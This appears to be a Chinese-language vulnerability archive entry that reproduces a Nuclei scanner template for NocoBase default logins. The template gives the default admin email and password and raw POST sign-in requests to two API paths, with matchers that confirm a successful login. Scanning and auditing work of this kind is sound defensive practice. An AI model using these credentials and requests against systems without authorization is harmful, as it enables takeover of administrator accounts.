---
title: 'nocobase-default-login: NocoBase - Default Login'
cve: ''
severity: 高危
type: ''
vendor: nocobase
product: NocoBase
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/nocobase/nocobase-default-login.yaml
biupoc_url: https://poc.biu.life/ti/NXkdeCscNbu30-k9_zFursKgz3NOc2Wy6Fu9fYFjBzKURIwRdRUWf0S-6SaH0Iqy04Ki9p7rGBbwQmbbM549
references:
- https://docs.nocobase.com/get-started/installation/create-nocobase-app
- https://pentest-tools.com/vulnerabilities-exploits/nocobase-default-login_27061
- https://forum.nocobase.com/t/default-login-to-nocobase-application/1738
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/nocobase/nocobase-default-login.yaml
- https://s4e.io/tools/nocobase-default-login-detection-scanner
- https://docs.nocobase.com/tutorials/v2/01-getting-started
- https://forum.nocobase.com/t/stuck-to-setup-custome-login-in-nocobase/7504
- https://www.nocobase.com/
- https://github.com/nocobase/nocobase
---

# nocobase-default-login: NocoBase - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/NXkdeCscNbu30-k9_zFursKgz3NOc2Wy6Fu9fYFjBzKURIwRdRUWf0S-6SaH0Iqy04Ki9p7rGBbwQmbbM549) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：NocoBase
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

NocoBase default login was discovered.

## PoC

```yaml
id: nocobase-default-login

info:
  name: NocoBase - Default Login
  author: Fur1na, icarot
  severity: high
  description: |
    NocoBase default login was discovered.
  reference:
    - https://www.nocobase.com/
    - https://github.com/nocobase/nocobase
    - https://docs.nocobase.com/welcome/getting-started/installation/docker-compose
  metadata:
    verified: true
    max-request: 2
    zoomeye-query: app="NocoBase"
  tags: default-login,nocobase,vuln

variables:
  username: "admin@nocobase.com"
  password: "admin123"

http:
  - raw:
      - |
        POST {{path}} HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

        {"account": "{{username}}", "password": "{{password}}"}

    payloads:
      path:
        - '/api/auth:signIn'
        - '/api/v1/auth/user/signin'

    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"username":'
          - '"email":'
          - 'systemSettings'
        condition: and

      - type: word
        part: content_type
        words:
          - "application/json"

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100f8333ad6116c640f723006e64babe39e8f2d77f6d3b57e65b9c8084e7dc13b8b022100dcc0135ba542cbacbe03f9e17cb24c39a9e836d0a8b765a784b220511f4e7e07:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_nocobase-default-login-nocobase-default-login.yaml`](../../pocs/2025/2025_nocobase-default-login-nocobase-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/nocobase/nocobase-default-login.yaml
- https://docs.nocobase.com/get-started/installation/create-nocobase-app
- https://pentest-tools.com/vulnerabilities-exploits/nocobase-default-login_27061
- https://forum.nocobase.com/t/default-login-to-nocobase-application/1738
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/nocobase/nocobase-default-login.yaml
- https://s4e.io/tools/nocobase-default-login-detection-scanner
- https://docs.nocobase.com/tutorials/v2/01-getting-started
- https://forum.nocobase.com/t/stuck-to-setup-custome-login-in-nocobase/7504
- https://www.nocobase.com/
- https://github.com/nocobase/nocobase
